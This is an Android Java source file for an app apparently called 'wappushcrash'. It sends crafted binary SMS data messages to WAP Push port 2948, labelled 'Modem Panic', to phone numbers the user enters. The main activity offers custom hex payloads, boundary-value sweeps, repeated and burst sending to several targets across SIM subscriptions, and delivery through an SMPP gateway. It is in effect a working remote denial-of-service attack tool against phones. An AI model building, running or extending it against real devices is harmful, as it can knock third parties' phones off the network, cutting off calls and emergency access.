package com.markb.wappushcrash;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.method.ScrollingMovementMethod;
import android.view.LayoutInflater;
import android.view.MotionEvent;
import android.view.View;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.EditText;
import android.widget.Spinner;
import android.widget.Switch;
import android.widget.TextView;
import android.widget.Toast;

import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class MainActivity extends Activity {

    // UI Components
    private EditText phoneInput, delayInput, maxPacketsInput, customHexInput;
    private Spinner senderSpinner, profileSpinner;
    private Switch silentModeSwitch;
    private TextView status, aboutBtn;
    private Button repeatBtn, stopBtn;

    // SMPP Inputs
    private EditText smppHostInput, smppPortInput, smppSystemIdInput, smppPasswordInput;

    // State
    private List<SubscriptionInfo> subs;
    private List<String> targetList = new ArrayList<>();
    private int currentTargetIndex = 0;

    private boolean isRepeating = false;
    private boolean isBurstMode = false;
    private boolean isSweepMode = false;
    private final Handler repeatHandler = new Handler(Looper.getMainLooper());
    private Runnable repeatRunnable;
    private int repeatCount = 0;
    private int maxPackets = 0;
    private long intervalDelay = 1200;
    private int currentSubIndex = 0;

    private BroadcastReceiver smsSentReceiver;
    private BroadcastReceiver smsDeliveredReceiver;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        // Initialize UI
        phoneInput = findViewById(R.id.phoneInput);
        senderSpinner = findViewById(R.id.senderSpinner);
        profileSpinner = findViewById(R.id.profileSpinner);
        customHexInput = findViewById(R.id.customHexInput);
        status = findViewById(R.id.status);
        aboutBtn = findViewById(R.id.aboutBtn);
        delayInput = findViewById(R.id.delayInput);
        maxPacketsInput = findViewById(R.id.maxPacketsInput);
        silentModeSwitch = findViewById(R.id.silentModeSwitch);

        smppHostInput = findViewById(R.id.smppHostInput);
        smppPortInput = findViewById(R.id.smppPortInput);
        smppSystemIdInput = findViewById(R.id.smppSystemIdInput);
        smppPasswordInput = findViewById(R.id.smppPasswordInput);

        status.setMovementMethod(new ScrollingMovementMethod());
        status.setOnTouchListener((v, event) -> {
            v.getParent().requestDisallowInterceptTouchEvent(true);
            if ((event.getAction() & MotionEvent.ACTION_MASK) == MotionEvent.ACTION_UP) {
                v.getParent().requestDisallowInterceptTouchEvent(false);
            }
            v.performClick();
            return false;
        });

        // About Dialog
        aboutBtn.setOnClickListener(v -> showAboutDialog());

        // Profile Spinner (Mode Selection)
        String[] profiles = {
                "WAP Push Port 2948 (Modem Panic)",
                "Custom Hex PDU",
                "Sweep (Boundary Test)"
        };
        ArrayAdapter<String> profileAdapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item, profiles);
        profileAdapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        profileSpinner.setAdapter(profileAdapter);

        profileSpinner.setOnItemSelectedListener(new android.widget.AdapterView.OnItemSelectedListener() {
            @Override
            public void onItemSelected(android.widget.AdapterView<?> parent, View view, int position, long id) {
                isSweepMode = (position == 2);
                if (isSweepMode) {
                    customHexInput.setText("// Auto-Generated Sweep Payloads");
                    customHexInput.setEnabled(false);
                } else {
                    customHexInput.setEnabled(true);
                    customHexInput.setText("");
                }
            }
            @Override
            public void onNothingSelected(android.widget.AdapterView<?> parent) {}
        });

        // Main Buttons
        Button sendBtn = findViewById(R.id.sendBtn);
        repeatBtn = findViewById(R.id.repeatBtn);
        stopBtn = findViewById(R.id.stopBtn);

        sendBtn.setOnClickListener(v -> sendCrashSms());
        repeatBtn.setOnClickListener(v -> toggleRepeat(false));
        repeatBtn.setOnLongClickListener(v -> {
            toggleRepeat(true);
            return true;
        });
        stopBtn.setOnClickListener(v -> stopRepeating());

        // SMPP Button
        Button smppBtn = findViewById(R.id.smppBtn);
        smppBtn.setOnClickListener(v -> sendViaSmpp());

        // Triage Button
        Button triageBtn = findViewById(R.id.triageBtn);
        triageBtn.setOnClickListener(v -> {
            String info = DeviceTriage.getPatchStatus();
            setLog(info);
        });

        // Clean Raw Button
        Button cleanBtn = findViewById(R.id.cleanBtn);
        cleanBtn.setOnClickListener(v -> {
            appendLog("Attempting to clean raw table...");
            new Thread(() -> {
                boolean success = DeviceTriage.cleanRawTable();
                runOnUiThread(() -> {
                    if (success) {
                        appendLog("[!] Raw table cleaned successfully.");
                    } else {
                        appendLog("[X] Clean failed. Root required.");
                    }
                });
            }).start();
        });

        // Modem Guide Button
        Button guideBtn = findViewById(R.id.guideBtn);
        guideBtn.setOnClickListener(v -> {
            setLog(ModemGuide.getGuide());
        });

        // SMS Receivers
        smsSentReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                if (getResultCode() != Activity.RESULT_OK) {
                    appendLog("[X] RADIO STACK: Send Failed (" + getResultCode() + ")");
                }
            }
        };

        smsDeliveredReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                if (getResultCode() == Activity.RESULT_OK) {
                    appendLog("[!] CARRIER ACK: DELIVERED");
                }
            }
        };

        int receiverFlags = android.os.Build.VERSION.SDK_INT >= 33 ? Context.RECEIVER_EXPORTED : 0;
        registerReceiver(smsSentReceiver, new IntentFilter("com.markb.wappushcrash.SMS_SENT"), receiverFlags);
        registerReceiver(smsDeliveredReceiver, new IntentFilter("com.markb.wappushcrash.SMS_DELIVERED"), receiverFlags);

        // Permissions
        requestPermissions(new String[]{
                Manifest.permission.SEND_SMS,
                Manifest.permission.READ_PHONE_NUMBERS,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.VIBRATE,
                Manifest.permission.POST_NOTIFICATIONS
        }, 1);

        populateSubs();

        // Auto-show About Dialog
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            if (!isFinishing()) aboutBtn.performClick();
        }, 300);
    }

    // --- Core Functions ---

    private void showAboutDialog() {
        AlertDialog.Builder builder = new AlertDialog.Builder(MainActivity.this);
        View dialogView = LayoutInflater.from(MainActivity.this).inflate(R.layout.dialog_about, null);
        builder.setView(dialogView);
        AlertDialog dialog = builder.create();
        if (dialog.getWindow() != null) {
            dialog.getWindow().setBackgroundDrawableResource(android.R.color.transparent);
        }
        dialogView.findViewById(R.id.closeBtn).setOnClickListener(view -> dialog.dismiss());
        dialog.show();
    }

    private void sendViaSmpp() {
        String host = smppHostInput.getText().toString().trim();
        String portStr = smppPortInput.getText().toString().trim();
        String sysId = smppSystemIdInput.getText().toString().trim();
        String pass = smppPasswordInput.getText().toString().trim();
        String target = phoneInput.getText().toString().trim();

        if (host.isEmpty() || portStr.isEmpty() || sysId.isEmpty() || pass.isEmpty() || target.isEmpty()) {
            appendLog("[X] Fill all SMPP & Target fields.");
            return;
        }

        new Thread(() -> {
            try {
                int port = Integer.parseInt(portStr);
                SmppClient client = new SmppClient();
                runOnUiThread(() -> appendLog("[...] Connecting to SMPP..."));
                
                if (client.connect(host, port, 5000)) {
                    if (client.bindTransmitter(sysId, pass, "")) {
                        runOnUiThread(() -> appendLog("[!] Bind OK"));
                        byte[] payload = getNextPayload();
                        if (client.submitSm("SODTEST", target, payload, 2948)) {
                            runOnUiThread(() -> appendLog("[!] Submit OK"));
                        } else {
                            runOnUiThread(() -> appendLog("[X] Submit Failed"));
                        }
                    } else {
                        runOnUiThread(() -> appendLog("[X] Bind Failed"));
                    }
                    client.disconnect();
                } else {
                    runOnUiThread(() -> appendLog("[X] Connection Failed"));
                }
            } catch (Exception e) {
                runOnUiThread(() -> appendLog("[X] SMPP Error: " + e.getMessage()));
            }
        }).start();
    }

    private byte[] getNextPayload() {
        if (isSweepMode) {
            long val = PayloadBuilder.getNextSweepValue();
            appendLog("Sweep: Testing 0x" + Long.toHexString(val).toUpperCase());
            return PayloadBuilder.buildWsp(val);
        }
        String customHex = customHexInput.getText().toString().trim();
        if (!customHex.isEmpty() && !customHex.startsWith("//")) {
            return parseHexBytes(customHex);
        }
        return PayloadBuilder.buildWsp(0x80000000L);
    }

    private byte[] parseHexBytes(String hexStr) {
        if (hexStr == null || hexStr.trim().isEmpty()) return PayloadBuilder.buildWsp(0x80000000L);
        String clean = hexStr.replaceAll("[^0-9A-Fa-f]", "");
        if (clean.length() % 2 != 0) clean = "0" + clean;
        byte[] data = new byte[clean.length() / 2];
        for (int i = 0; i < data.length; i++) {
            try { data[i] = (byte) Integer.parseInt(clean.substring(i * 2, i * 2 + 2), 16); } catch (Exception ignored) {}
        }
        return data.length > 0 ? data : PayloadBuilder.buildWsp(0x80000000L);
    }

    // --- SMS Sending Logic ---

    private void toggleRepeat(boolean burst) {
        if (isRepeating) stopRepeating();
        else startRepeating(burst);
    }

    private void startRepeating(boolean burst) {
        parseTargets();
        if (targetList.isEmpty()) { setLog("Enter target phone number(s)."); return; }
        if (checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) return;

        try {
            intervalDelay = Long.parseLong(delayInput.getText().toString().trim());
            maxPackets = Integer.parseInt(maxPacketsInput.getText().toString().trim());
        } catch (NumberFormatException e) {
            intervalDelay = burst ? 50 : 1200;
            maxPackets = 0;
        }

        isRepeating = true;
        isBurstMode = burst;
        repeatCount = 0;
        currentSubIndex = 0;
        PayloadBuilder.resetSweep();

        repeatBtn.setText(isBurstMode ? "BURST" : "STOP");
        status.setText("[STREAM ACTIVE] Delay: " + intervalDelay + "ms | Max: " + (maxPackets == 0 ? "Inf" : maxPackets));

        repeatRunnable = new Runnable() {
            @Override
            public void run() {
                if (!isRepeating) return;
                if (maxPackets > 0 && repeatCount >= maxPackets) {
                    appendLog("[!] Max packets reached. Auto-stopping.");
                    stopRepeating();
                    return;
                }
                boolean success = executeSend(false, getNextTarget());
                if (success) {
                    repeatCount++;
                    appendLog("Packet #" + repeatCount + " -> " + getNextTarget());
                }
                repeatHandler.postDelayed(this, intervalDelay);
            }
        };
        repeatHandler.post(repeatRunnable);
    }

    private String getNextTarget() {
        if (targetList.isEmpty()) return "";
        String target = targetList.get(currentTargetIndex);
        currentTargetIndex = (currentTargetIndex + 1) % targetList.size();
        return target;
    }

    private int getCurrentSubId() {
        if (subs == null || subs.isEmpty()) return -1;
        if (isBurstMode) {
            currentSubIndex = (currentSubIndex + 1) % subs.size();
        } else {
            currentSubIndex = senderSpinner.getSelectedItemPosition();
            if (currentSubIndex < 0 || currentSubIndex >= subs.size()) currentSubIndex = 0;
        }
        return subs.get(currentSubIndex).getSubscriptionId();
    }

    private void stopRepeating() {
        if (!isRepeating) return;
        isRepeating = false;
        if (repeatRunnable != null) repeatHandler.removeCallbacks(repeatRunnable);
        repeatBtn.setText("REPEAT");
        appendLog("[STREAM HALTED] Total: " + repeatCount);
    }

    private void sendCrashSms() {
        parseTargets();
        if (targetList.isEmpty()) { setLog("Enter target phone number(s)."); return; }
        executeSend(true, targetList.get(0));
    }

    private boolean executeSend(boolean updateStatus, String dest) {
        if (dest.isEmpty()) return false;
        try {
            int subId = getCurrentSubId();
            byte[] pdu = getNextPayload();

            PendingIntent sentPI = PendingIntent.getBroadcast(this, 0, new Intent("com.markb.wappushcrash.SMS_SENT"), PendingIntent.FLAG_IMMUTABLE);
            PendingIntent deliveredPI = PendingIntent.getBroadcast(this, 0, new Intent("com.markb.wappushcrash.SMS_DELIVERED"), PendingIntent.FLAG_IMMUTABLE);

            SmsManager mgr = getSystemService(SmsManager.class).createForSubscriptionId(subId);
            mgr.sendDataMessage(dest, null, (short) 2948, pdu, sentPI, deliveredPI);

            if (updateStatus) {
                Vibrator vibrator = getSystemService(Vibrator.class);
                if (vibrator != null) vibrator.vibrate(VibrationEffect.createOneShot(250, VibrationEffect.DEFAULT_AMPLITUDE));
                status.setText("Dispatched to " + dest + " via SubId " + subId + "\nPayload: " + bytesToHex(pdu));
            }
            return true;
        } catch (Exception e) {
            if (updateStatus) status.setText("Send error: " + e.getMessage());
            return false;
        }
    }

    private String bytesToHex(byte[] bytes) {
        StringBuilder sb = new StringBuilder();
        for (byte b : bytes) sb.append(String.format("%02X ", b));
        return sb.toString().trim();
    }

    // --- Utility Functions ---

    private void parseTargets() {
        String input = phoneInput.getText().toString().trim();
        targetList.clear();
        if (input.isEmpty()) return;
        String[] parts = input.split(",");
        for (String p : parts) {
            String clean = p.trim();
            if (!clean.isEmpty()) targetList.add(clean);
        }
        currentTargetIndex = 0;
    }

    private void appendLog(String message) {
        status.append("\n" + message);
        scrollToBottom();
    }

    private void setLog(String message) {
        status.setText(message);
        scrollToBottom();
    }

    private void scrollToBottom() {
        if (status != null) {
            status.post(() -> {
                if (status.getLayout() != null) {
                    int scrollAmount = status.getLayout().getLineTop(status.getLineCount()) - status.getHeight();
                    status.scrollTo(0, Math.max(0, scrollAmount));
                }
            });
        }
    }

    private void populateSubs() {
        try {
            SubscriptionManager sm = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm == null) return;
            if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) return;
            subs = sm.getActiveSubscriptionInfoList();
            if (subs == null || subs.isEmpty()) return;

            String[] items = new String[subs.size()];
            for (int i = 0; i < subs.size(); i++) {
                SubscriptionInfo s = subs.get(i);
                items[i] = "subId " + s.getSubscriptionId() + " — " + s.getDisplayName();
            }
            ArrayAdapter<String> adapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item, items);
            adapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
            senderSpinner.setAdapter(adapter);
            status.setText("System ready.");
        } catch (Exception e) {
            status.setText("SIM error: " + e.getMessage());
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        populateSubs();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        stopRepeating();
        if (smsSentReceiver != null) unregisterReceiver(smsSentReceiver);
        if (smsDeliveredReceiver != null) unregisterReceiver(smsDeliveredReceiver);
    }
}
